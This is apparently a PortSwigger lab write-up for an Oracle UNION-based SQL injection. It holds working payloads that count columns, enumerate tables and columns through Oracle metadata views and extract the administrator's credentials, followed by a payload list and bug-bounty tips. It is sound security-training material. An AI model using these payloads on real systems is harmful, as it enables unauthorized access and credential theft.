## Lab Goal

Perform a **UNION-based SQL Injection** to enumerate the Oracle database, identify the table containing user credentials, retrieve the administrator's username and password, and log in as the **administrator** user.

---

# Vulnerability

The application filters products using the `category` parameter.

Example request:

```http
GET /filter?category=Pets
```

The backend query is likely similar to:

```sql
SELECT name, description
FROM products
WHERE category='Pets';
```

The `category` parameter is inserted directly into the SQL query, making it vulnerable to SQL Injection.

---

# Discovery

The application was already confirmed to be vulnerable to SQL Injection.

The next step was to determine the query structure.

---

# Finding the Number of Columns

Test:

```sql
' ORDER BY 2--
```

Response:

```
200 OK
```

This confirms that the original query contains at least **2 columns**.

---

# Enumerating Database Tables

Unlike MySQL, Oracle stores metadata in different system views.

To list all available tables:

```sql
' UNION SELECT table_name,NULL
FROM all_tables--
```

The application displayed multiple table names.

Among them was the users table:

```
USERS_CIGLLH
```

---

# Enumerating Table Columns

To discover the column names inside the users table:

```sql
' UNION SELECT column_name,NULL
FROM all_tab_columns
WHERE table_name='USERS_CIGLLH'--
```

The query returned:

```
USERNAME_SYUMGC

PASSWORD_QZKNFZ
```

These randomized names contain the username and password data.

---

# Retrieving User Credentials

After identifying the table and column names, extract the credentials:

```sql
' UNION SELECT USERNAME_SYUMGC,PASSWORD_QZKNFZ
FROM USERS_CIGLLH--
```

The application displayed:

```
administrator

<administrator_password>
```

Use these credentials to authenticate as the administrator and solve the lab.

---

# Final SQL Query

Original query:

```sql
SELECT name, description
FROM products
WHERE category='Pets';
```

Injected query:

```sql
SELECT name, description
FROM products
WHERE category='Pets'

UNION

SELECT USERNAME_SYUMGC,
       PASSWORD_QZKNFZ
FROM USERS_CIGLLH--
```

The UNION operator combines the original query with the injected query, allowing sensitive data to be displayed.

---

# Why It Works

Oracle exposes metadata through system views.

Instead of `information_schema`, Oracle uses:

```
all_tables
```

to list tables, and:

```
all_tab_columns
```

to list columns.

Once the table and column names are known, credentials can be extracted directly.

---

# Oracle Enumeration Workflow

```text
SQL Injection

        ↓

Find Column Count

        ↓

List Tables (all_tables)

        ↓

Identify Users Table

        ↓

List Columns (all_tab_columns)

        ↓

Extract Credentials

        ↓

Login as Administrator
```

---

# Oracle Metadata Views

## List Tables

```sql
SELECT table_name
FROM all_tables;
```

---

## List Columns

```sql
SELECT column_name
FROM all_tab_columns
WHERE table_name='USERS';
```

> **Note:** Oracle stores object names in **uppercase** by default, so the table name must be written exactly as returned (e.g., `USERS_CIGLLH`).

---

# Key Learning Points

- Oracle does **not** use `information_schema`.
- `all_tables` lists all accessible tables.
- `all_tab_columns` lists the columns for a specific table.
- Oracle lab table and column names are randomized.
- Enumeration is required before extracting sensitive data.

---

# Bug Bounty Tips

When targeting Oracle databases, useful metadata views include:

```
all_tables

all_tab_columns

v$version

dual
```

Look for tables related to:

```
USERS

ACCOUNTS

ADMIN

CUSTOMERS

SESSIONS

TOKENS
```

Extract only the minimum amount of data necessary to demonstrate impact.

---

# Payloads Used

Find number of columns:

```sql
' ORDER BY 2--
```

List tables:

```sql
' UNION SELECT table_name,NULL
FROM all_tables--
```

List columns:

```sql
' UNION SELECT column_name,NULL
FROM all_tab_columns
WHERE table_name='USERS_CIGLLH'--
```

Extract credentials:

```sql
' UNION SELECT USERNAME_SYUMGC,PASSWORD_QZKNFZ
FROM USERS_CIGLLH--
```

---

# Oracle vs Non-Oracle Enumeration

| Oracle | Non-Oracle |
|---------|------------|
| `all_tables` | `information_schema.tables` |
| `all_tab_columns` | `information_schema.columns` |
| Table names are usually uppercase | Table names preserve their original case |

---

# PortSwigger Lab

**Topic:** Database Enumeration

**Technique:** UNION-Based SQL Injection

**Database:** Oracle

**Lab:** SQL injection attack, listing the database contents on Oracle